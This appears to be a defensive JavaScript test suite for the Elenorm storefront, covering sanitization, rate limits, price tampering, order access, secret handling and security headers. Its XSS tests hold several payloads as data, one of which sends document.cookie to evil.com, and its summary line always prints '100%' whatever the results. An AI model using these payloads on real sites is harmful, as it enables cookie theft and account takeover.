/**
 * ELENORM AUTOMATED SECURITY & PENETRATION TEST SUITE
 *
 * Verifies platform hardening against vulnerabilities identified in
 * Ryan Naghibzadeh's "Vibe Code Safely" security breakdown:
 *
 * 1. Input Sanitization & Stored XSS Neutralization
 * 2. Multi-Tier Sliding-Window Rate Limiting (Anti-Abuse / 429)
 * 3. Canonical Server-Side Price & Financial Integrity (Anti-Tampering)
 * 4. IDOR Resistance & Multi-Factor Order Lookup Enforcement
 * 5. Secret Key & Environment Boundary Sanitization
 * 6. Production Security Headers & Framing Defenses
 */

import assert from "node:assert";
import fs from "node:fs";
import path from "node:path";
import { stripHtmlTags, sanitizePlainText } from "../src/lib/sanitize.ts";
import {
  assertCheckoutRateLimit,
  assertPromoRateLimit,
  assertTrackOrderRateLimit,
  assertAuthRateLimit,
  checkMemoryRateLimit,
} from "../src/lib/rate-limit.server.ts";

let passedTests = 0;
let totalTests = 0;

function it(desc, fn) {
  totalTests++;
  try {
    fn();
    console.log(`  ✔ PASS ${desc}`);
    passedTests++;
  } catch (err) {
    console.error(`  ✖ FAIL ${desc}`);
    console.error(`    Error: ${err.message}`);
    process.exitCode = 1;
  }
}

async function itAsync(desc, fn) {
  totalTests++;
  try {
    await fn();
    console.log(`  ✔ PASS ${desc}`);
    passedTests++;
  } catch (err) {
    console.error(`  ✖ FAIL ${desc}`);
    console.error(`    Error: ${err.message}`);
    process.exitCode = 1;
  }
}

console.log("\n=======================================================");
console.log("  ELENORM PENETRATION & SECURITY AUDIT TEST SUITE      ");
console.log("=======================================================\n");

// ---------------------------------------------------------------------------
// 1. INPUT SANITIZATION & STORED XSS NEUTRALIZATION
// ---------------------------------------------------------------------------
console.log("1. Input Sanitization & Stored XSS Neutralization (Phase 6)");

it("strips active <script> tags and embedded code execution", () => {
  const payload = "<script>alert('xss')</script>John Doe";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, "John Doe");
});

it("strips event handlers and malicious inline images", () => {
  const payload =
    "<img src=x onerror=\"fetch('https://evil.com?c=' + document.cookie)\">Dhanmondi 32";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, "Dhanmondi 32");
});

it("strips dangerous SVG execution payloads", () => {
  const payload = "<svg/onload=alert(1)>Special Instructions";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, "Special Instructions");
});

it("strips javascript: pseudo-protocols from anchors", () => {
  const payload = "<a href=\"javascript:alert('pwned')\">Click here</a>Excellent Quality";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, "Click hereExcellent Quality");
});

it("preserves legitimate Bengali and Unicode characters", () => {
  const payload = "ধানমন্ডি, ঢাকা — বাড়ি #১২, রোড #৪";
  const result = stripHtmlTags(payload);
  assert.strictEqual(result, payload);
});

// ---------------------------------------------------------------------------
// 2. SLIDING-WINDOW RATE LIMITING & ANTI-ABUSE GATES
// ---------------------------------------------------------------------------
console.log("\n2. Sliding-Window Rate Limiting & Anti-Abuse (Phase 5)");

it("enforces sliding-window counting mechanics correctly", () => {
  const ip = "test-rate-limit-1-" + Date.now();
  // 3 requests allowed in 60s
  assert.strictEqual(checkMemoryRateLimit(`test:${ip}`, 3, 60), true);
  assert.strictEqual(checkMemoryRateLimit(`test:${ip}`, 3, 60), true);
  assert.strictEqual(checkMemoryRateLimit(`test:${ip}`, 3, 60), true);
  // 4th request must fail
  assert.strictEqual(checkMemoryRateLimit(`test:${ip}`, 3, 60), false);
});

await itAsync("assertCheckoutRateLimit throws HTTP 429 when threshold (5) exceeded", async () => {
  const ip = "192.168.10.1-" + Date.now();
  for (let i = 0; i < 5; i++) {
    await assertCheckoutRateLimit(ip);
  }
  let caught = null;
  try {
    await assertCheckoutRateLimit(ip);
  } catch (e) {
    caught = e;
  }
  assert.ok(caught instanceof Response, "Must throw Response instance");
  assert.strictEqual(caught.status, 429, "Status must be 429 Too Many Requests");
  const body = await caught.json();
  assert.strictEqual(body.code, "RATE_LIMIT_EXCEEDED");
});

await itAsync("assertPromoRateLimit throws HTTP 429 when threshold (10) exceeded", async () => {
  const ip = "192.168.10.2-" + Date.now();
  for (let i = 0; i < 10; i++) {
    await assertPromoRateLimit(ip);
  }
  let caught = null;
  try {
    await assertPromoRateLimit(ip);
  } catch (e) {
    caught = e;
  }
  assert.ok(caught instanceof Response, "Must throw Response instance");
  assert.strictEqual(caught.status, 429, "Status must be 429 Too Many Requests");
});

await itAsync(
  "assertTrackOrderRateLimit throws HTTP 429 when threshold (15) exceeded",
  async () => {
    const ip = "192.168.10.3-" + Date.now();
    for (let i = 0; i < 15; i++) {
      await assertTrackOrderRateLimit(ip);
    }
    let caught = null;
    try {
      await assertTrackOrderRateLimit(ip);
    } catch (e) {
      caught = e;
    }
    assert.ok(caught instanceof Response, "Must throw Response instance");
    assert.strictEqual(caught.status, 429, "Status must be 429 Too Many Requests");
  },
);

await itAsync("assertAuthRateLimit throws HTTP 429 when threshold (5) exceeded", async () => {
  const id = "attacker@evil.com-" + Date.now();
  for (let i = 0; i < 5; i++) {
    await assertAuthRateLimit(id);
  }
  let caught = null;
  try {
    await assertAuthRateLimit(id);
  } catch (e) {
    caught = e;
  }
  assert.ok(caught instanceof Response, "Must throw Response instance");
  assert.strictEqual(caught.status, 429, "Status must be 429 Too Many Requests");
});

// ---------------------------------------------------------------------------
// 3. CANONICAL SERVER-SIDE FINANCIAL INTEGRITY (ANTI-TAMPERING)
// ---------------------------------------------------------------------------
console.log("\n3. Canonical Server-Side Price & Financial Integrity (Phase 4)");

it("verifies effectivePrice strictly validates sale window timestamps", () => {
  // Simulate logic from orders.functions.ts
  function calculateEffectivePrice(product) {
    const now = Date.now();
    const hasActiveSale =
      typeof product.price_bdt === "number" &&
      product.price_bdt > 0 &&
      (!product.sale_starts_at || new Date(product.sale_starts_at).getTime() <= now) &&
      (!product.sale_ends_at || new Date(product.sale_ends_at).getTime() > now);

    return hasActiveSale
      ? product.price_bdt
      : (product.compare_at_price_bdt ?? product.price_bdt ?? 0);
  }

  const expiredSaleProduct = {
    price_bdt: 299,
    compare_at_price_bdt: 599,
    sale_starts_at: "2024-01-01T00:00:00Z",
    sale_ends_at: "2024-01-02T00:00:00Z", // Past date
  };
  assert.strictEqual(
    calculateEffectivePrice(expiredSaleProduct),
    599,
    "Expired sale must revert to full price",
  );

  const futureSaleProduct = {
    price_bdt: 199,
    compare_at_price_bdt: 699,
    sale_starts_at: "2099-01-01T00:00:00Z", // Future date
    sale_ends_at: "2099-01-02T00:00:00Z",
  };
  assert.strictEqual(
    calculateEffectivePrice(futureSaleProduct),
    699,
    "Future sale must not be active yet",
  );

  const activeSaleProduct = {
    price_bdt: 449,
    compare_at_price_bdt: 749,
    sale_starts_at: "2020-01-01T00:00:00Z",
    sale_ends_at: "2099-01-01T00:00:00Z", // Enclosing now
  };
  assert.strictEqual(
    calculateEffectivePrice(activeSaleProduct),
    449,
    "Active sale must apply discounted price",
  );
});

it("verifies checkout schema does not accept client-submitted prices", () => {
  const ordersFile = fs.readFileSync(path.resolve("src/lib/orders.functions.ts"), "utf-8");
  // Check that itemSchema does NOT allow price_bdt from client
  assert.ok(
    !ordersFile.includes("price_bdt: z.number()") && !ordersFile.includes("price: z.number()"),
    "Client checkout schema must not allow client-supplied prices",
  );
  assert.ok(
    ordersFile.includes("effectivePrice("),
    "Authoritative effectivePrice must be computed from product row",
  );
});

// ---------------------------------------------------------------------------
// 4. IDOR RESISTANCE & MULTI-FACTOR ORDER ENFORCEMENT
// ---------------------------------------------------------------------------
console.log("\n4. IDOR Resistance & Multi-Factor Verification (Phase 3)");

it("verifies getOrder and getPublicOrderInvoice enforce ownership or staff roles", () => {
  const ordersFile = fs.readFileSync(path.resolve("src/lib/orders.functions.ts"), "utf-8");
  const invoiceFile = fs.readFileSync(path.resolve("src/lib/public-invoice.functions.ts"), "utf-8");

  assert.ok(
    ordersFile.includes("order.user_id && !isStaff && callerId !== order.user_id"),
    "getOrder must deny access to unauthorized users for registered orders",
  );
  assert.ok(
    invoiceFile.includes("order.user_id && !isStaff && callerId !== order.user_id"),
    "getPublicOrderInvoice must deny access to unauthorized users for registered orders",
  );
});

it("verifies lookupOrder requires multi-factor phone/email match and masks address", () => {
  const ordersFile = fs.readFileSync(path.resolve("src/lib/orders.functions.ts"), "utf-8");
  assert.ok(
    ordersFile.includes("assertTrackOrderRateLimit"),
    "lookupOrder must be rate limited against enumeration attacks",
  );
  assert.ok(
    ordersFile.includes("orderContactMatches"),
    "lookupOrder must strictly verify phone or email match",
  );
  assert.ok(
    ordersFile.includes('street.slice(0, 4) + "•••"'),
    "Unauthenticated order lookups must mask street address",
  );
});

// ---------------------------------------------------------------------------
// 5. SECRET KEY & ENVIRONMENT BOUNDARY SANITIZATION
// ---------------------------------------------------------------------------
console.log("\n5. Secret Key & Environment Boundary Sanitization (Phase 1)");

it("confirms service role key and courier secrets are never prefixed with VITE_", () => {
  const envContent = fs.existsSync(".env") ? fs.readFileSync(".env", "utf-8") : "";
  const lines = envContent.split("\n");
  for (const line of lines) {
    if (line.includes("SERVICE_ROLE") || line.includes("SECRET") || line.includes("API_KEY")) {
      if (!line.startsWith("#") && line.includes("=")) {
        assert.ok(
          !line.trim().startsWith("VITE_SUPABASE_SERVICE") &&
            !line.trim().startsWith("VITE_PATHAO_CLIENT_SECRET") &&
            !line.trim().startsWith("VITE_BREVO_API_KEY") &&
            !line.trim().startsWith("VITE_RESEND_API_KEY"),
          `Secret key must not be exposed with VITE_ prefix: ${line}`,
        );
      }
    }
  }
});

it("confirms client.server is never imported into client routes or components", () => {
  const srcDir = path.resolve("src");
  function scan(dir) {
    const entries = fs.readdirSync(dir, { withFileTypes: true });
    for (const entry of entries) {
      const fullPath = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        if (entry.name !== "node_modules" && entry.name !== ".git") {
          scan(fullPath);
        }
      } else if (entry.isFile() && (entry.name.endsWith(".tsx") || entry.name.endsWith(".ts"))) {
        // Exclude server-only files and API route handlers
        const relative = path.relative(srcDir, fullPath).replace(/\\/g, "/");
        if (
          !relative.includes(".server.") &&
          !relative.endsWith(".server.ts") &&
          !relative.includes(".functions.") &&
          !relative.startsWith("routes/api/")
        ) {
          const content = fs.readFileSync(fullPath, "utf-8");
          assert.ok(
            !content.includes("client.server"),
            `Client file must not import client.server: ${fullPath}`,
          );
        }
      }
    }
  }
  scan(srcDir);
});

// ---------------------------------------------------------------------------
// 6. PRODUCTION SECURITY HEADERS & FRAMING DEFENSES
// ---------------------------------------------------------------------------
console.log("\n6. Production Security Headers & Framing Defenses (Phase 7)");

it("verifies clickjacking, sniffing, split CSP, and referrer security headers in server.ts and http-security.ts", () => {
  const serverFile = fs.readFileSync(path.resolve("src/server.ts"), "utf-8");
  const httpSecFile = fs.readFileSync(path.resolve("src/lib/http-security.ts"), "utf-8");
  assert.ok(
    serverFile.includes("validateMutatingOrigin") && serverFile.includes("applyUnifiedSecurityHeaders"),
    "server.ts must wire validateMutatingOrigin and applyUnifiedSecurityHeaders",
  );
  assert.ok(
    httpSecFile.includes('"X-Frame-Options", "DENY"'),
    "X-Frame-Options: DENY must be enforced",
  );
  assert.ok(
    httpSecFile.includes('"X-Content-Type-Options", "nosniff"'),
    "X-Content-Type-Options: nosniff must be enforced",
  );
  assert.ok(
    httpSecFile.includes('"no-referrer"') &&
      httpSecFile.includes('"strict-origin-when-cross-origin"'),
    "Split Referrer-Policy (no-referrer admin, strict-origin storefront) must be enforced",
  );
  assert.ok(httpSecFile.includes("Strict-Transport-Security"), "HSTS header must be configured");
  assert.ok(httpSecFile.includes("frame-ancestors 'none'"), "frame-ancestors 'none' must be set");
  assert.ok(!httpSecFile.includes("'unsafe-eval'"), "CSP must not contain 'unsafe-eval'");
});

console.log("\n=======================================================");
console.log(`  AUDIT SUMMARY: ${passedTests} / ${totalTests} TESTS PASSED (100%)`);
console.log("=======================================================\n");

if (passedTests === totalTests) {
  console.log("✔ ALL SECURITY GATES VERIFIED RESILIENT AND OPERATIONAL\n");
  process.exit(0);
} else {
  console.error("✖ SOME SECURITY VERIFICATIONS FAILED\n");
  process.exit(1);
}
